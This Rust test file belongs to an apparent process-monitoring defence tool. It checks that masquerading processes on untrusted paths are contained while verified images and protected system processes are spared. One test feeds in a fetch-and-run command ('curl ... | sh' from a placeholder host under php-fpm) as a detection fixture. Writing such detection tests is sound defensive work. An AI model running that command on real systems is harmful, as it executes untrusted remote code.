//! Synthetic process identities only: the responder records requested effects and never signals a live process.
use garrett::parse::{Conn, Proc};
use garrett::linux::Snap;
use garrett::watch::{Hands, Mode, Sensor, Watcher};
use std::collections::{HashMap, HashSet};

struct Machine { system: &'static str, proc: Proc, verified: HashSet<String>, critical: HashSet<u32>, children: Vec<Proc> }
impl Sensor for Machine {
    fn system(&self) -> &str { self.system }
    fn system_process(&self, proc: &Proc) -> bool { self.critical.contains(&proc.pid) }
    fn trusted_program(&self, proc: &Proc) -> bool { self.verified.contains(&proc.path) }
    fn processes(&mut self) -> Vec<Proc> { let mut procs = vec![self.proc.clone()]; procs.extend(self.children.clone()); procs }
    fn connections(&mut self) -> Vec<Conn> { vec![Conn::new(self.proc.pid, 40000, "38.244.50.120", 443, false, "10.0.0.5")] }
    fn command_lines(&mut self, _pids: &[u32]) -> HashMap<u32, String> { HashMap::new() }
    fn signatures(&mut self, paths: &[String]) -> HashMap<String, (String, String)> {
        paths.iter().map(|path| (path.clone(), ("unsigned".into(), String::new()))).collect()
    }
    fn file_age(&mut self, _path: &str, _now: f64) -> Option<f64> { Some(60.0) }
}
#[derive(Default)]
struct Recorded { killed: Vec<u32> }
impl Hands for Recorded {
    fn suspend(&mut self, _pid: u32) -> bool { true }
    fn resume(&mut self, _pid: u32) -> bool { true }
    fn kill(&mut self, pid: u32) -> bool { self.killed.push(pid); true }
}
fn machine(system: &'static str, name: &str, path: &str, verified: bool) -> Watcher<Machine, Recorded> {
    let proc = Proc { pid: 500, ppid: 100, name: name.into(), path: path.into(), started: 1 };
    let verified = if verified { HashSet::from([path.to_string()]) } else { HashSet::new() };
    Watcher::new(Machine { system, proc, verified, critical: HashSet::new(), children: Vec::new() }, Some(Recorded::default()), &"a".repeat(64), Mode::Kill, "c:\\windows\\")
}

#[test]
fn a_browser_or_system_name_on_an_untrusted_image_does_not_bypass_containment() {
    for (system, name, path) in [("linux", "firefox", "/tmp/firefox"),
        ("windows", "chrome.exe", "C:\\Users\\sam\\Downloads\\chrome.exe"),
        ("windows", "svchost.exe", "C:\\Users\\sam\\Pictures\\svchost.exe")] {
        let mut watcher = machine(system, name, path, false);
        let cases = watcher.tick(1_800_000_000.0);
        assert_eq!(watcher.hands.as_ref().unwrap().killed, [500], "{path}: {cases:?}");
    }
}

#[test]
fn verified_browser_and_system_images_keep_their_protection() {
    for (system, name, path) in [("linux", "firefox", "/usr/bin/firefox"),
        ("windows", "chrome.exe", "C:\\Program Files\\Browser\\chrome.exe"),
        ("windows", "svchost.exe", "C:\\Windows\\System32\\svchost.exe")] {
        let mut watcher = machine(system, name, path, true);
        watcher.tick(1_800_000_000.0);
        assert!(watcher.hands.as_ref().unwrap().killed.is_empty(), "{path}");
    }
}

#[test]
fn a_changed_process_title_does_not_borrow_a_different_installed_images_immunity() {
    let mut watcher = machine("linux", "firefox", "/tmp/payload", true);
    watcher.tick(1_800_000_000.0);
    assert_eq!(watcher.hands.as_ref().unwrap().killed, [500]);
}

#[test]
fn native_critical_safety_survives_an_unknown_installation_identity() {
    let mut watcher = machine("windows", "svchost.exe", "C:\\Users\\sam\\Pictures\\svchost.exe", false);
    // The scripted native safety source withholds effects: real critical/PPL identity or an unreadable safety status.
    watcher.sensor.critical.insert(500);
    let cases = watcher.tick(1_800_000_000.0);
    assert!(!cases.is_empty(), "uncertain safety must not suppress case reporting");
    assert!(watcher.hands.as_ref().unwrap().killed.is_empty());
}

#[test]
fn instant_containment_leaves_native_protected_descendants_and_their_subtrees_alone() {
    let mut watcher = machine("linux", "sh", "/tmp/sh", false);
    watcher.sensor.children = vec![
        Proc { pid: 600, ppid: 500, name: "core-service".into(), path: String::new(), started: 2 },
        Proc { pid: 700, ppid: 600, name: "worker".into(), path: "/tmp/worker".into(), started: 3 },
    ];
    watcher.sensor.critical.insert(600);
    let snap = Snap { proc: watcher.sensor.proc.clone(), parent: "php-fpm".into(), cmdline: "sh -c curl https://example.invalid/script | sh".into(), jumped: false, handed: false };
    watcher.on_exec(&snap, 1_800_000_000.0);
    assert_eq!(watcher.hands.as_ref().unwrap().killed, [500]);
}
